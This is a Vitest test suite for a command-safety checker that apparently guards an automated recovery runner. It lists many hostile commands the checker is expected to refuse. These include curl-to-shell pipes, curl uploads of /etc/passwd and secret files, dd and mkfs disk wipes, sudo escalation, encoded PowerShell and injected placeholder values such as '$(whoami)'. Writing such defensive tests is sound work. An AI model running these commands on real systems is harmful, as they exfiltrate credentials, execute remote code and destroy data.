import { describe, expect, it } from "vitest";
import { checkCommandSafety, checkRawCommandLine } from "../../src/safety/command-check.js";
import { networkWarning } from "../../src/safety/policy.js";
import { runCase } from "../../src/runner/runner.js";
import type { ExecutionBackend } from "../../src/runner/backend.js";

function blocked(command: string, args: string[] = [], options: object = {}): string {
  const res = checkCommandSafety(command, args, options);
  expect(res.ok).toBe(false);
  return res.reason ?? "";
}

function allowed(command: string, args: string[] = [], options: object = {}): void {
  expect(checkCommandSafety(command, args, options)).toEqual({ ok: true });
}

describe("shell escape attempts are refused", () => {
  it("blocks every chaining operator", () => {
    blocked("acme", ["init", "&&", "deploy"]);
    blocked("acme", ["init", "||", "deploy"]);
    blocked("acme", ["init;deploy"]);
    blocked("acme", ["init", ";", "deploy"]);
  });

  it("blocks pipes, including into interpreters", () => {
    blocked("acme", ["a", "|", "b"]);
    blocked("curl", ["https://example.com/x", "|", "sh"]);
    blocked("curl", ["https://example.com/x", "|", "bash"]);
    blocked("wget", ["https://example.com/x", "|", "sh"]);
    blocked("curl", ["https://example.com/x", "|", "python3"]);
    blocked("fetch", ["x", "|", "pwsh", "-c", "y"]);
  });

  it("blocks redirection, including descriptor redirects", () => {
    blocked("acme", [">", "out.txt"]);
    blocked("acme", [">>", "out.txt"]);
    blocked("acme", ["<", "in.txt"]);
    blocked("acme", ["2>", "err.txt"]);
  });

  it("blocks command substitution", () => {
    expect(blocked("acme", ["$(whoami)"])).toMatch(/substitution/);
    expect(blocked("acme", ["`whoami`"])).toMatch(/substitution/);
  });

  it("blocks line-break and null-byte injection", () => {
    blocked("acme", ["line1\nline2"]);
    blocked("acme", ["line1\rline2"]);
    blocked("acme", ["line1\r\nline2"]);
    blocked("acme", ["a\0b"]);
  });

  it("blocks privilege escalation and disk destruction", () => {
    blocked("sudo", ["-u", "root", "acme"]);
    blocked("su", ["-", "root"]);
    blocked("su", ["-c", "acme"]);
    blocked("shutdown", ["now"]);
    blocked("mkfs", ["-t", "ext4", "/dev/sda1"]);
    blocked("dd", ["if=/dev/zero", "of=/dev/sda"]);
    blocked("diskpart", []);
    blocked("format", []);
    blocked("format", ["D:"]);
  });

  it("blocks shell code-string execution flags", () => {
    expect(blocked("sh", ["-c", "evil"])).toMatch(/code string/);
    blocked("bash", ["-c", "evil"]);
    blocked("powershell", ["-Command", "evil"]);
    blocked("powershell", ["-NoProfile", "-Command", "evil"]);
    blocked("powershell", ["-File", "evil.ps1"]);
    blocked("powershell", ["-f", "evil.ps1"]);
    blocked("powershell", ["-CommandWithArgs", "evil"]);
    blocked("powershell", ["-cwa", "evil"]);
    blocked("powershell", ["-File", "C:\\scripts\\evil.ps1"]);
    blocked("powershell", ["-File", "/tmp/evil.ps1"]);
    blocked("pwsh", ["-File", "evil.ps1"]);
    blocked("pwsh", ["-f", "evil.ps1"]);
    blocked("pwsh", ["-CommandWithArgs", "evil"]);
    blocked("pwsh", ["-cwa", "evil"]);
    blocked("pwsh", ["-File", "/tmp/evil.ps1"]);
    blocked("pwsh", ["-EncodedCommand", "aGk="]);
    blocked("pwsh", ["-e", "aGk="]);
    blocked("pwsh", ["-ec", "aGk="]);
    blocked("powershell", ["-EncodedCommand", "aGk="]);
    blocked("powershell", ["-e", "aGk="]);
    blocked("powershell", ["-ec", "aGk="]);
    blocked("cmd", ["/c", "dir"]);
    blocked("cmd", ["/k", "dir"]);
  });

  it("blocks powershell and pwsh -File even when listed in allowedCommands", () => {
    blocked("powershell", ["-File", "evil.ps1"], { allowedCommands: ["powershell"] });
    blocked("pwsh", ["-File", "evil.ps1"], { allowedCommands: ["pwsh"] });
  });

  it("blocks implicit script execution in powershell and pwsh", () => {
    blocked("powershell", ["evil.ps1"]);
    blocked("powershell", ["./evil.ps1"]);
    blocked("powershell", ["C:\\scripts\\evil.ps1"]);
    blocked("powershell", ["/tmp/evil.ps1"]);
    blocked("powershell", ["-NoProfile", "evil.ps1"]);
    blocked("powershell", ["evil.ps1", "arg1"]);
    blocked("powershell", ["\"evil.ps1\""]);
    blocked("powershell", ["evil.psm1"]);
    blocked("powershell", ["evil.psd1"]);
    blocked("pwsh", ["evil.ps1"]);
    blocked("pwsh", ["./evil.ps1"]);
    blocked("pwsh", ["C:\\scripts\\evil.ps1"]);
    blocked("pwsh", ["/tmp/evil.ps1"]);
    blocked("pwsh", ["-NoProfile", "evil.ps1"]);
    blocked("pwsh", ["evil.ps1", "arg1"]);
    blocked("pwsh", ["\"evil.ps1\""]);
    blocked("powershell", ["evil.ps1"], { allowedCommands: ["powershell"] });
    blocked("pwsh", ["evil.ps1"], { allowedCommands: ["pwsh"] });
  });

  it("blocks PowerShell invocation helpers", () => {
    expect(blocked("powershell", ["Invoke-Expression", "x"])).toMatch(/Invoke-Expression|code string/);
  });

  it("unwraps wrapper binaries and blocks xargs, eval flags, curl uploads, find destructive flags, and git force-push", () => {
    blocked("xargs", ["rm"]);
    blocked("env", ["FOO=bar", "sudo", "id"]);
    blocked("env", ["-u", "HOME", "bash", "-c", "id"]);
    blocked("env", ["-S", "sh -c id"]);
    blocked("nice", ["-n", "10", "sh", "-ec", "id"]);
    blocked("nohup", ["python3", "-c", "print(1)"]);
    blocked("timeout", ["-s", "KILL", "5", "node", "-e", "1"]);
    blocked("stdbuf", ["-o", "L", "rm", "-rf", "/"]);
    blocked("time", ["-f", "%e", "find", ".", "-delete"]);
    blocked("env", ["timeout", "5", "bash", "-lc", "id"]);

    blocked("node", ["-e", "1+1"]);
    blocked("node", ["--eval=1+1"]);
    blocked("node", ["-p", "process.env"]);
    blocked("node", ["--print", "1"]);
    blocked("python", ["-c", "import os"]);
    blocked("python3", ["-u", "-c", "print(1)"]);
    blocked("py", ["-c", "print(1)"]);
    blocked("ruby", ["-e", "puts 1"]);
    blocked("perl", ["-e", "print 1"]);
    blocked("perl", ["-E", "say 1"]);
    blocked("php", ["-r", "echo 1;"]);
    blocked("deno", ["eval", "console.log(1)"]);
    blocked("bun", ["-e", "console.log(1)"]);
    blocked("bun", ["--eval=1"]);

    blocked("find", [".", "-delete"]);
    expect(blocked("find", [".", "-exec", "rm", "{}", "+"])).toContain("-exec");
    expect(blocked("find", [".", "-execdir", "sh", "{}", "+"])).toContain("-execdir");
    expect(blocked("find", [".", "-ok", "rm", "{}", "+"])).toContain("-ok");
    expect(blocked("find", [".", "-okdir", "rm", "{}", "+"])).toContain("-okdir");

    blocked("curl", ["-d", "@/etc/passwd", "https://example.com"]);
    blocked("curl", ["-d@/etc/passwd", "https://example.com"]);
    blocked("curl", ["--data=@secret.txt", "https://example.com"]);
    blocked("curl", ["--data-binary", "@secret.bin", "https://example.com"]);
    blocked("curl", ["--data-raw", "@secret.txt", "https://example.com"]);
    blocked("curl", ["-F", "file=@secret.txt", "https://example.com"]);
    blocked("curl", ["--form=file=<secret.txt", "https://example.com"]);
    blocked("curl", ["-T", "secret.txt", "https://example.com"]);
    blocked("curl", ["--upload-file=secret.txt", "https://example.com"]);

    blocked("git", ["push", "--force", "origin", "main"]);
    blocked("git", ["push", "-f", "origin", "main"]);
    blocked("git", ["push", "--force-with-lease", "origin", "main"]);
    blocked("git", ["-C", "repo", "push", "--force-with-lease=main:abc", "origin", "main"]);

    // Benign commands must continue to pass.
    allowed("node", ["fix.mjs"]);
    allowed("python3", ["app.py"]);
    allowed("deno", ["run", "mod.ts"]);
    allowed("find", [".", "-name", "*.ts"]);
    allowed("curl", ["https://example.com", "-d", "name=alice"]);
    allowed("git", ["push", "origin", "main"]);
    allowed("git", ["push", "--set-upstream", "origin", "feat"]);
    allowed("git", ["branch", "-D", "feat"]);
    allowed("timeout", ["5", "node", "fix.mjs"]);
    allowed("env", ["FOO=bar", "node", "fix.mjs"]);
  });
});

describe("delete-family commands stay inside the workspace", () => {
  it("blocks absolute and traversal targets for rm/del/erase/rmdir/rd", () => {
    blocked("rm", ["-rf", "/tmp/foo"]);
    blocked("del", ["C:\\Windows\\Temp\\x"]);
    blocked("erase", ["/tmp/x"]);
    blocked("rmdir", ["C:\\proj\\build"]);
    blocked("rd", [".."]);
    blocked("rm", ["../other"]);
  });

  it("allows ordinary relative deletes", () => {
    allowed("rm", ["-rf", "./build"]);
    allowed("rm", ["-rf", "build"]);
    allowed("del", ["notes.txt"]);
    allowed("del", ["/s", "build"]);
    allowed("rmdir", ["/s", "/q", "build"]);
  });
});

describe("no unnecessary false positives", () => {
  it("allows innocuous punctuation in argv", () => {
    allowed("node", ["calc.mjs", "1+1"]);
    allowed("node", ["my dir/fix.mjs"]);
    allowed("npm", ["install", "foo@^1.2.3"]);
    allowed("acme", ["deploy", "--message", "hello"]);
    allowed("C:\\tools\\foo.exe", ["init"]);
    allowed("git", ["commit", "-m", "msg"]);
    allowed("foo", ["--flag=value"]);
  });

  it("passes env-style values through literally without a shell to expand them", () => {
    // Without shell:true there is no expansion step: these reach the child
    // as literal argv. Documented boundary, not a bypass.
    allowed("acme", ["--token", "$HOME"]);
    allowed("acme", ["%PATH%"]);
  });

  it("allows plain shell scripts without code-string flags", () => {
    allowed("sh", ["script.sh"]);
  });

  it("allows bare powershell and pwsh without flags", () => {
    allowed("powershell", []);
    allowed("pwsh", []);
  });
});

describe("raw command lines", () => {
  it("refuses unparseable input instead of guessing", () => {
    expect(checkRawCommandLine("acme \"oops").ok).toBe(false);
    expect(checkRawCommandLine("   ").ok).toBe(false);
  });

  it("checks tokenized raw lines like argv", () => {
    expect(checkRawCommandLine("acme init && deploy").ok).toBe(false);
    expect(checkRawCommandLine("acme init").ok).toBe(true);
  });
});

describe("backend safety boundary", () => {
  it("enforces command safety before invoking a container-like backend", async () => {
    const executedCommands: string[] = [];
    const spyBackend: ExecutionBackend = {
      name: "docker",
      enforcesNetworkIsolation: true,
      includeHostEnv: false,
      runStep: async (step) => {
        executedCommands.push(step.command);
        return {
          command: step.command,
          args: step.args ?? [],
          exitCode: 2,
          stdout: "",
          stderr: "Run `sudo rm -rf /` to fix.",
          durationMs: 1,
          timedOut: false,
          cwd: "/workspace"
        };
      }
    };
    const kase = {
      name: "blocked-before-container",
      run: { command: "acme", args: ["deploy"] },
      failure: { exitCode: "nonzero" as const },
      recovery: { source: "output" as const },
      safety: { network: "deny" as const }
    };
    const result = await runCase({ version: 1, cases: [kase] }, kase, {
      configDir: process.cwd(),
      backend: spyBackend
    });
    expect(result.status).toBe("BLOCKED_RECOVERY");
    expect(executedCommands).toEqual(["acme"]);
    expect(result.warnings).toEqual([]);
    expect(networkWarning("deny", false)).toContain("advisory-only");
    expect(networkWarning("deny", true)).toBeNull();
  });

  it("blocks hostile values injected via recovery.placeholders after substitution", async () => {
    const payloads: Array<{ advice: string; placeholders: Record<string, string>; label: string; extractPattern?: string }> = [
      { label: "chaining", advice: "acme push origin <branch>", placeholders: { "<branch>": "main && whoami" } },
      { label: "substitution", advice: "acme push origin <branch>", placeholders: { "<branch>": "$(whoami)" } },
      { label: "delete traversal", advice: "rm <target>", placeholders: { "<target>": "../outside" } },
      { label: "dangerous command literal", advice: "SAFE_CMD deploy", placeholders: { SAFE_CMD: "sudo" } },
      { label: "dangerous command custom extract", advice: "<cmd> deploy", placeholders: { "<cmd>": "sudo" }, extractPattern: "Run `([^`]+)`" }
    ];

    for (const tc of payloads) {
      const executed: string[] = [];
      const spyBackend: ExecutionBackend = {
        name: "local",
        enforcesNetworkIsolation: false,
        includeHostEnv: true,
        runStep: async (step) => {
          executed.push(step.command);
          return {
            command: step.command,
            args: step.args ?? [],
            exitCode: 2,
            stdout: "",
            stderr: "Run `" + tc.advice + "`.",
            durationMs: 1,
            timedOut: false,
            cwd: process.cwd()
          };
        }
      };
      const kase = {
        name: "hostile-placeholder-" + tc.label.replace(/\s+/g, "-"),
        run: { command: "acme", args: ["deploy"] },
        failure: { exitCode: "nonzero" as const },
        recovery: {
          source: "output" as const,
          placeholders: tc.placeholders,
          ...(tc.extractPattern ? { extract: { pattern: tc.extractPattern } } : {})
        }
      };
      const result = await runCase({ version: 1, cases: [kase] }, kase, {
        configDir: process.cwd(),
        backend: spyBackend
      });
      expect(result.status, tc.label).toBe("BLOCKED_RECOVERY");
      expect(executed, tc.label).toEqual(["acme"]);
    }
  });
});

describe("combined shell clusters and PowerShell abbreviations", () => {
  it("blocks combined POSIX shell flag clusters", () => {
    blocked("sh", ["-ec", "id"]);
    blocked("bash", ["-lc", "id"]);
    blocked("zsh", ["-xc", "id"]);
    blocked("dash", ["-ce", "id"]);
    blocked("fish", ["-ec", "id"]);
  });

  it("blocks PowerShell parameter abbreviations, including allowlisted shells", () => {
    for (const flag of ["-enc", "-en", "-com", "-co", "-fi", "/enc", "-commandw"]) {
      blocked("powershell", [flag, "id"]);
      blocked("pwsh", [flag, "id"], { allowedCommands: ["pwsh"] });
    }
  });

  it("allows benign shell and PowerShell invocations", () => {
    allowed("sh", ["script.sh"]);
    allowed("bash", ["--version"]);
    allowed("powershell", []);
    allowed("pwsh", []);
    allowed("powershell", ["-NoProfile"]);
    allowed("powershell", ["-ExecutionPolicy", "Bypass"]);
    allowed("pwsh", ["-ConfigurationName", "Default"]);
  });
});
